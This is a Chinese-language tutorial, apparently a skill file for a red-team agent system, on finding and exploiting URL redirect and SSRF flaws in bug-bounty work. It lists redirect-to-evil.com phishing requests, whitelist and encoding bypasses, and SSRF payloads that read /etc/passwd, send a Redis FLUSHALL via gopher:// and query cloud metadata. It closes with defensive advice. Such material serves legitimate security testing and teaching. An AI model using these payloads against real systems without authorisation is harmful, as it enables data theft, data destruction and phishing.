# URL 重定向与 SSRF 漏洞专项

> 基于《url重定向漏洞.pdf》、《重定向.pdf》内容整理，覆盖 URL 重定向与 SSRF 漏洞的高频利用手法。

---

## 一、URL 重定向漏洞

### 1.1 漏洞原理

**核心原理**：应用程序未校验用户提供的 URL，导致可以将用户重定向到恶意站点。

**常见重定向参数**：
| 参数名 | 说明 |
|--------|------|
| `redirect` | 重定向目标 URL |
| `redirect_to` | 重定向目标 URL |
| `redirect_url` | 重定向目标 URL |
| `return` | 返回 URL |
| `return_to` | 返回 URL |
| `next` | 下一个 URL |
| `url` | URL |
| `target` | 目标 URL |
| `destination` | 目标 URL |

### 1.2 利用手法

**实战案例（百度邮箱重定向）**：
```
正常请求：
GET /?redirect_to=https://www.baidu.com/ HTTP/1.1

重定向响应：
HTTP/1.1 302 Found
Location: https://www.baidu.com/

攻击请求：
GET /?redirect_to=https://www.evil.com/ HTTP/1.1

重定向响应：
HTTP/1.1 302 Found
Location: https://www.evil.com/   ← 重定向到恶意站点！
```

**钓鱼攻击**：
```
1. 构造钓鱼 URL：
   https://www.baidu.com/?redirect_to=https://www.evil.com/

2. 发送给受害者
3. 受害者点击，看到的是 baidu.com（可信）
4. 重定向后，跳转到 evil.com（恶意）
5. 受害者输入账号密码，被窃取！
```

### 1.3 绕过技巧

**1. 域名白名单绕过**：
```
原始请求：
GET /?redirect_to=https://www.evil.com/ HTTP/1.1

绕过尝试1（使用可信域名作为参数）：
GET /?redirect_to=https://www.baidu.com/?u=https://www.evil.com/ HTTP/1.1

绕过尝试2（使用可信域名作为子域名）：
GET /?redirect_to=https://www.evil.com/.baidu.com/ HTTP/1.1
```

**2. 关键词白名单绕过**：
```
原始请求：
GET /?redirect_to=https://www.evil.com/ HTTP/1.1

绕过尝试（使用白名单关键词）：
GET /?redirect_to=https://www.evil.com/baidu.com HTTP/1.1
```

**3. 编码绕过**：
```
原始请求：
GET /?redirect_to=https://www.evil.com/ HTTP/1.1

绕过尝试（URL 编码）：
GET /?redirect_to=https%3A%2F%2Fwww.evil.com%2F HTTP/1.1

绕过尝试（双重编码）：
GET /?redirect_to=%253A%252F%252Fwww.evil.com%252F HTTP/1.1
```

---

## 二、SSRF 漏洞#

### 2.1 漏洞原理

**核心原理**：攻击者可以发起任意网络请求，读取内网资源、攻击内网服务。

**常见 SSRF 功能点**：
| 功能点 | 请求类型 | 危害等级 |
|--------|----------|----------|
| **图片下载** | GET | 高危 |
| **文件导入** | POST | 高危 |
| **Webhook** | POST | 高危 |
| **URL 预览** | GET | 中危 |

### 2.2 利用手法

**1. 读取本地文件**：
```
正常请求：
POST /api/fetch HTTP/1.1
{
    "url": "https://example.com/image.jpg"
}

攻击请求：
POST /api/fetch HTTP/1.1
{
    "url": "file:///etc/passwd"
}
```

**2. 攻击内网服务**：
```
正常请求：
POST /api/fetch HTTP/1.1
{
    "url": "https://example.com/image.jpg"
}

攻击请求（Redis 未授权访问）：
POST /api/fetch HTTP/1.1
{
    "url": "gopher://127.0.0.1:6379/_*1%0d%0a$8%0d%0aflushall%0d%0a"
}
```

**3. 攻击云元数据服务**：
```
正常请求：
POST /api/fetch HTTP/1.1
{
    "url": "https://example.com/image.jpg"
}

攻击请求（阿里云元数据）：
POST /api/fetch HTTP/1.1
{
    "url": "http://100.100.100.200/latest/meta-data/"
}
```

### 2.3 绕过技巧

**1. 域名白名单绕过**：
```
原始请求：
POST /api/fetch HTTP/1.1
{
    "url": "https://www.evil.com/"
}

绕过尝试（使用可信域名作为参数）：
POST /api/fetch HTTP/1.1
{
    "url": "https://www.baidu.com/?u=https://www.evil.com/"
}
```

**2. IP 白名单绕过**：
```
原始请求：
POST /api/fetch HTTP/1.1
{
    "url": "https://www.evil.com/"
}

绕过尝试（使用 127.0.0.1 的十进制表示）：
POST /api/fetch HTTP/1.1
{
    "url": "http://2130706433/"   ← 127.0.0.1 的十进制
}
```

**3. 编码绕过**：
```
原始请求：
POST /api/fetch HTTP/1.1
{
    "url": "https://www.evil.com/"
}

绕过尝试（URL 编码）：
POST /api/fetch HTTP/1.1
{
    "url": "https%3A%2F%2Fwww.evil.com%2F"
}
```

---

## 三、URL 重定向与 SSRF 漏洞挖掘技巧#

### 3.1 信息收集

**目标**：找到可以重定向或发起网络请求的功能点（登录、分享、图片下载、Webhook 等）

**常见功能点**：
| 功能点 | 请求类型 | 危害等级 |
|--------|----------|----------|
| **登录后的重定向** | GET | 低危 |
| **分享功能** | GET | 低危 |
| **图片下载** | GET | 高危 |
| **文件导入** | POST | 高危 |
| **Webhook** | POST | 高危 |
| **URL 预览** | GET | 中危 |

### 3.2 漏洞测试#

**步骤1：抓取重定向或网络请求的数据包**
```
使用 Burp Suite 抓取分享功能的数据包：
GET /share?redirect_to=https://www.baidu.com/ HTTP/1.1
```

**步骤2：检查是否有防护**
```
检查项：
1. 域名白名单：是否只允许可信域名？
2. 关键词白名单：是否只允许包含特定关键词的 URL？
3. IP 白名单：是否只允许公网 IP？
```

**步骤3：尝试绕过**
```
1. 域名白名单绕过：
   redirect_to=https://www.baidu.com/?u=https://www.evil.com/

2. 关键词白名单绕过：
   redirect_to=https://www.evil.com/baidu.com

3. 编码绕过：
   redirect_to=https%3A%2F%2Fwww.evil.com%2F
```

---

## 四、与其他 Skill 的协同#

### 4.1 协同矩阵

| 协同 Skill | 协同方式 | 典型场景 |
|------------|----------|----------|
| **api-tester** | URL 重定向与 SSRF 接口测试 | 测试 /api/redirect、/api/fetch 等接口 |
| **js-reverse-mcp** | 前端 JS 中查找重定向与 SSRF 端点 | 在 JS 文件中搜索 redirect、fetch、url 等关键词 |
| **pentest-workflow** | 作为 Phase 2 的测试项 | 在测试阶段，优先测试 URL 重定向与 SSRF 漏洞 |
| **memory** | URL 重定向与 SSRF 绕过技巧录入 | 发现新的绕过手法，录入 `08_logic/` |

### 4.2 典型工作流#

```
[目标：某教育 SRC]

Step 1：信息收集
    ↓
    找到分享功能点
    ↓
    观察是否有 redirect_to 参数

Step 2：漏洞测试（按优先级）
    ↓
    1. URL 重定向测试（修改 redirect_to 参数）
    ↓
    2. 如果失败，尝试绕过（域名白名单绕过、关键词白名单绕过、编码绕过）
    ↓
    3. SSRF 测试（修改 url 参数）
    ↓
    4. 如果失败，尝试绕过（域名白名单绕过、IP 白名单绕过、编码绕过）

Step 3：漏洞利用
    ↓
    URL 重定向 → 钓鱼攻击
    ↓
    SSRF → 读取本地文件、攻击内网服务、攻击云元数据服务

Step 4：报告编写
    ↓
    归档至 work-space/[目标]/findings/
```

---

## 五、实战技巧总结#

### 5.1 高效挖掘流程#

```
1. 注册账号，登录目标网站
2. 遍历所有功能点，找到可以重定向或发起网络请求的点
3. 抓取数据包，观察参数
4. 测试 URL 重定向（修改 redirect_to、return_to、next 等参数）
5. 如果成功，利用（钓鱼攻击）
6. 如果失败，尝试绕过（域名白名单绕过、关键词白名单绕过、编码绕过）
7. 测试 SSRF（修改 url、link、image 等参数）
8. 如果成功，利用（读取本地文件、攻击内网服务、攻击云元数据服务）
9. 如果失败，尝试绕过（域名白名单绕过、IP 白名单绕过、编码绕过）
10. 所有方法都失败 → 放弃，换下一个目标
```

### 5.2 高频漏洞类型速查#

| 漏洞类型 | 测试难度 | 赏金 | 出现频率 |
|----------|----------|------|----------|
| URL 重定向 | ⭐⭐ | 低危 50 元 | ⭐⭐⭐ |
| SSRF（读取本地文件） | ⭐⭐⭐ | 高危 500-5000 元 | ⭐⭐⭐ |
| SSRF（攻击内网服务） | ⭐⭐⭐⭐ | 严重 5000-50000 元 | ⭐⭐ |
| SSRF（攻击云元数据服务） | ⭐⭐⭐ | 严重 5000-50000 元 | ⭐⭐ |

---

## 六、防御建议#

### 6.1 服务端防护#

1. **URL 重定向防护**：
   - 使用白名单校验重定向目标 URL（只允许可信域名）
   - 禁止使用 `redirect_to` 参数直接重定向，使用 Token 映射

2. **SSRF 防护**：
   - 使用白名单校验 URL（只允许公网 IP、可信域名）
   - 禁止访问内网 IP（如：127.0.0.1、169.254.169.254）
   - 禁用不需要的协议（如：file://、gopher://）

### 6.2 客户端防护#

1. **提示用户**：
   - 在重定向前，提示用户"即将离开当前站点，是否继续？"

2. **使用 Token 映射**：
   - 不使用 `redirect_to=https://www.evil.com/`，使用 `redirect_to=token123`，服务端映射为真实 URL

---

**版本**：v1.0  
**最后更新**：2026-06-15  
**作者**：RedTeam Skill System（基于《url重定向漏洞.pdf》内容）  
**状态**：✅ 已完成
